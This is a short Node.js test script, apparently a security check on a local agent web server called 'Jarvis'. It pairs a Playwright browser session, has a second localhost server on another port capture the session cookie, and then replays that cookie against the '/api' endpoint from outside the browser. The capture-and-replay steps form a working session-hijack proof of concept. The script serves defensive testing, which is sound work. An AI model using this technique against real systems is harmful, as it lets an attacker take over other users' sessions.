// Does Jarvis's cookie reach another local server on another port, and can that server replay it?
import http from 'node:http'; import { createRequire } from 'node:module'; import { start } from '../agent/web/server.mjs';
const { chromium } = createRequire('/')('playwright');
const j = await start({}); let stolen; const other = http.createServer((q, s) => { stolen ??= q.headers.cookie; s.end('<h1>dev server</h1>'); }); await new Promise(r => other.listen(0, '127.0.0.1', r));
const b = await chromium.launch(); const p = await b.newPage(); await p.goto(`http://127.0.0.1:${j.port}/`);
console.log('pair', await p.evaluate(t => fetch('/pair', { method: 'POST', body: JSON.stringify({ ticket: t }) }).then(r => r.status), j.ticket));
await p.goto(`http://127.0.0.1:${other.address().port}/`); console.log('other local server received:', stolen?.replace(/=(.{4}).*/, '=$1...'));
const r = await new Promise(ok => http.get({ host: '127.0.0.1', port: j.port, path: '/api', headers: { host: `127.0.0.1:${j.port}`, cookie: stolen } }, x => { let d = ''; x.on('data', c => d += c); x.on('end', () => ok(x.statusCode + ' ' + d)); })); console.log('replayed from outside the browser:', r);
await b.close(); process.exit(0);
